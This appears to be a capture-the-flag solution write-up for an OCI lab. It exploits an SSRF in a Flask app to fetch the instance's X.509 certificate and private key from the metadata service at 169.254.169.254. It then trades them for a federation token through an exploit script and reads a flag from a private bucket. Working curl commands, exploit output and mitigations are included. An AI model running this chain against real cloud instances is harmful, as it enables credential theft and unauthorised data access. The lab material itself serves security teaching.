# Solution: Instance Principal Takeover via SSRF

## Overview

You have access to a web application ("A(sk)nimal") running on a private OCI Compute instance. The app has a **Mystery Animal** feature that fetches arbitrary URLs - a classic Server-Side Request Forgery (SSRF) vulnerability. The instance has an **Instance Principal** identity with permissions to read from a private Object Storage bucket. Your goal is to exploit the SSRF to steal the instance's identity material from the IMDS, use it to obtain a federation token, and read the flag from the bucket.

## Step 0: Access the application

The app is on a private instance — connect via SSH tunnel through the bastion. Get the connection details from Terraform output:

```bash
terraform output
```

Start the tunnel (or copy the `ssh_tunnel_to_app` output directly):

```bash
ssh -i terraform/ociguana-bastion.pem -fN -L 8080:<app_private_ip>:8080 opc@<bastion_public_ip>
```

Verify the app is reachable:

```bash
$ curl -s http://localhost:8080/health
{"status": "healthy", "zoo": "open"}
```

## Step 1: Discover the SSRF vector

List the available animals:

```bash
$ curl -s http://localhost:8080/api/animals | python3 -m json.tool
{
    "bella": {
        "emoji": "\ud83d\udc30",
        "name": "Bella the Bunny",
        "personality": "An excitable bunny who hops to conclusions but is surprisingly accurate.",
        "species": "rabbit"
    },
    "custom": {
        "emoji": "\ud83c\udfad",
        "name": "Mystery Animal",
        "personality": "A mysterious creature that can fetch wisdom from any source...",
        "species": "unknown"
    },
    "gerald": {
        "emoji": "\ud83d\udc10",
        "name": "Gerald the Goat",
        "personality": "A know-it-all philosopher goat who answers everything with dramatic flair.",
        "species": "goat"
    },
    "professor_peck": {
        "emoji": "\ud83d\udc14",
        "name": "Professor Peck",
        "personality": "A scholarly chicken who clucks between words and cites obscure sources.",
        "species": "chicken"
    }
}
```

The **Mystery Animal** (`custom`) accepts a user-supplied `source_url` - our SSRF entry point. The other animals use hardcoded Wikipedia URLs.

## Step 2: SSRF to IMDS - enumerate the instance

OCI's Instance Metadata Service (IMDS) is accessible at `169.254.169.254`. Since this environment has IMDSv1 enabled, simple GET requests work with no special headers.

Fetch the instance metadata:

```bash
$ curl -s -X POST http://localhost:8080/api/ask \
    -H "Content-Type: application/json" \
    -d '{"animal_id":"custom","question":"metadata","source_url":"http://169.254.169.254/opc/v1/instance/"}' \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['response'])"
```

Key fields from the response:

```json
{
  "availabilityDomain": "ESKG:EU-FRANKFURT-1-AD-1",
  "canonicalRegionName": "eu-frankfurt-1",
  "compartmentId": "ocid1.compartment.oc1..aaaa...",
  "displayName": "ociguana-petting-zoo",
  "id": "ocid1.instance.oc1.eu-frankfurt-1.anthe...",
  "definedTags": {
    "Oracle-Tags": {
      "CreatedBy": "default/user@example.com"
    }
  }
}
```

This reveals the **region**, **compartment OCID**, **instance OCID**, and who created it.

Fetch VNIC (network) information:

```bash
$ curl -s -X POST http://localhost:8080/api/ask \
    -H "Content-Type: application/json" \
    -d '{"animal_id":"custom","question":"vnics","source_url":"http://169.254.169.254/opc/v1/vnics/"}' \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['response'])"
```

```json
[
    {
        "macAddr": "02:00:17:11:55:88",
        "privateIp": "10.0.1.179",
        "subnetCidrBlock": "10.0.1.0/24",
        "virtualRouterIp": "10.0.1.1",
        "vlanTag": 2237,
        "vnicId": "ocid1.vnic.oc1.eu-frankfurt-1.abthe..."
    }
]
```

## Step 3: Steal the Instance Principal identity material

This is where OCI differs fundamentally from other cloud providers. OCI's IMDS exposes **raw X.509 certificates and a private key** at `/opc/v1/identity/`. You must use these — including the **intermediate certificate** — to sign a request to the OCI auth service to obtain a federation token. In other providers, SSRF against the metadata service yields temporary bearer credentials (access key + secret + session token) that you can use directly — no additional cryptographic steps required.

Steal the three identity files:

```bash
# Leaf certificate (identifies the instance)
$ curl -s -X POST http://localhost:8080/api/ask \
    -H "Content-Type: application/json" \
    -d '{"animal_id":"custom","question":"cert","source_url":"http://169.254.169.254/opc/v1/identity/cert.pem"}' \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['response'])" > cert.pem

# Instance private key (signs federation requests)
$ curl -s -X POST http://localhost:8080/api/ask \
    -H "Content-Type: application/json" \
    -d '{"animal_id":"custom","question":"key","source_url":"http://169.254.169.254/opc/v1/identity/key.pem"}' \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['response'])" > key.pem

# Intermediate CA certificate (chain to OCI root)
$ curl -s -X POST http://localhost:8080/api/ask \
    -H "Content-Type: application/json" \
    -d '{"animal_id":"custom","question":"intermediate","source_url":"http://169.254.169.254/opc/v1/identity/intermediate.pem"}' \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['response'])" > intermediate.pem
```

Verify the stolen material:

```bash
$ openssl x509 -in cert.pem -noout -subject -issuer
subject=CN=ocid1.instance.oc1.eu-frankfurt-1.anthe...,
        OU=opc-certtype:instance,
        OU=opc-compartment:ocid1.compartment.oc1..aaaa...,
        OU=opc-instance:ocid1.instance.oc1.eu-frankfurt-1.anthe...,
        OU=opc-tenant:ocid1.tenancy.oc1..aaaa...
issuer=OU=opc-device:fa:42:00:...,
       CN=PKISVC Identity Intermediate eu-frankfurt-1

$ openssl rsa -in key.pem -check -noout
RSA key ok
```

The certificate's subject contains the **instance OCID**, **compartment OCID**, and **tenancy OCID** - everything needed to authenticate.

## Step 4: Obtain a federation token

OCI requires an extra step beyond credential theft: exchanging the X.509 identity material for a **short-lived security token** via the regional auth service. The intermediate certificate is critical here — it is included in the federation request body and is required by the auth service to validate the certificate chain. In other providers, stolen metadata credentials are immediately usable without this additional exchange.

The exploit script (`exploit.py`) automates this. The key steps are:

1. **Generate a session key pair** - a temporary RSA key; the public half goes into the token request, the private half signs subsequent API calls.
2. **Build the X509FederationRequest** - send the certificate body, session public key, and **intermediate certificate** to `https://auth.<region>.oraclecloud.com/v1/x509`. The intermediate cert is required to validate the chain of trust.
3. **Sign the request** using the stolen `key.pem` with key ID format `<tenancy_ocid>/fed-x509/<sha1_fingerprint>`.
4. **Receive a JWT security token** - valid for ~30 minutes.

```bash
$ python3 exploit.py
============================================================
  OCI Instance Principal SSRF Exploit
============================================================

[1] Loading stolen identity material...
    cert.pem:          3117 bytes
    key.pem:           1674 bytes
    intermediate.pem:  2097 bytes
    Tenancy OCID: ocid1.tenancy.oc1..aaaa...
    Cert fingerprint (SHA1): XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX:XX

[2] Requesting federation token from https://auth.eu-frankfurt-1.oraclecloud.com/v1/x509...
[*] Federation request status: 200
[+] Got security token (3389 chars)

[3] Reading flag.txt from ociguana-petting-zoo-secrets...
[*] Object Storage GET flag.txt: 200
[+] Content:
FLAG{oci_instance_principal_ssrf_to_bucket_read}

============================================================
```

## Step 5: Read the flag from Object Storage

With the security token, API calls are signed using the session private key with key ID `ST$<token>`. The exploit script sends a signed GET request to the Object Storage API:

```
GET /n/<namespace>/b/<bucket>/o/flag.txt
Host: objectstorage.<region>.oraclecloud.com
Authorization: Signature version="1",keyId="ST$eyJra...",algorithm="rsa-sha256",...
```

## Kill Chain Summary

```
                                        ┌───────────────────────┐
                                        │  Attacker workstation │
                                        └───────────┬───────────┘
                                                    │
                        ┌───────────────────────┐   │ SSH tunnel (port 8080)
                        │   Bastion (public)    │ ◄─┘
                        └──────────┬────────────┘
                                   │ private network
                        ┌──────────▼─────────────┐
                        │  A(sk)nimal app        │
                        │  (Flask on port 8080)  │
                        │                        │  SSRF
                        │  Mystery Animal ───────┼──────► 169.254.169.254
                        │                        │         (OCI IMDS)
                        └────────────────────────┘
                                                           │
                                            extract        │
                                          ┌────────────────┘
                                          │  cert.pem
                                          │  key.pem
                                          │  intermediate.pem
                                          ▼
                                ┌──────────────────────┐
                                │  OCI Auth Service    │
                                │  /v1/x509            │
                                │  (federation token)  │
                                └─────────┬────────────┘
                                          │ security token
                                          ▼
                                ┌──────────────────────┐
                                │  Object Storage API  │
                                │  GET flag.txt        │
                                └──────────────────────┘
```

| Step | Action | Target |
|------|--------|--------|
| 1 | Discover SSRF in Mystery Animal | `POST /api/ask` with `source_url` |
| 2 | Fetch instance metadata | `http://169.254.169.254/opc/v1/instance/` |
| 3 | Steal identity material | `.../v1/identity/cert.pem`, `key.pem`, `intermediate.pem` |
| 4 | Exchange for federation token (requires intermediate cert) | `POST https://auth.<region>.oraclecloud.com/v1/x509` |
| 5 | Read flag from private bucket | `GET https://objectstorage.<region>.oraclecloud.com/n/.../flag.txt` |

## What Makes This OCI-Specific

| Aspect | OCI | Other Providers |
|--------|-----|-----------------|
| IMDS credential format | X.509 certificates + RSA private key | Temporary access key + secret + session token |
| Post-SSRF usage | Must exchange certs for a federation token via auth service | Credentials are directly usable in SDK/CLI |
| Token lifetime | ~30 minutes (federation token), cert rotated every ~2 hours | Up to several hours (role session) |

The critical difference is the **two-step authentication flow**: even after stealing the identity material, the attacker must understand OCI's X.509 federation protocol — including the requirement for the intermediate certificate — to actually use it. This makes the attack harder to execute ad-hoc but does not prevent exploitation - an attacker with a prepared script (like `exploit.py`) can complete the full chain in seconds.

## Mitigations

- **Disable IMDSv1** - set `are_legacy_imds_endpoints_disabled = true` on the instance. This forces requests to include the `Authorization: Bearer Oracle` header, which most simple SSRF vectors (plain GET via `requests.get`) cannot inject.
- **Network segmentation** - restrict SSRF impact with egress security rules or a Web Application Firewall.
- **Validate user input** - the app should allowlist URL schemes and destinations, blocking `169.254.169.254` and other internal ranges.
- **Least-privilege IAM** - scope dynamic group policies with conditions (`where target.bucket.name = '...'`) and limit actions to only what is necessary.
- **Monitor IMDS access** - unusual patterns of IMDS identity endpoint access from an instance may indicate compromise.

## Key Takeaway

OCI's Instance Principal mechanism provides cryptographic identity material rather than bearer credentials. While this adds a layer of complexity for attackers (they must perform X.509 federation with the intermediate certificate rather than directly using stolen keys), it does **not** prevent SSRF-based credential theft. The fundamental vulnerability is that **IMDSv1 is enabled**, allowing unauthenticated access to the metadata endpoints. The fix: disable IMDSv1 to enforce the `Authorization: Bearer Oracle` header requirement, prevent SSRF at the application layer, and apply least-privilege policies.
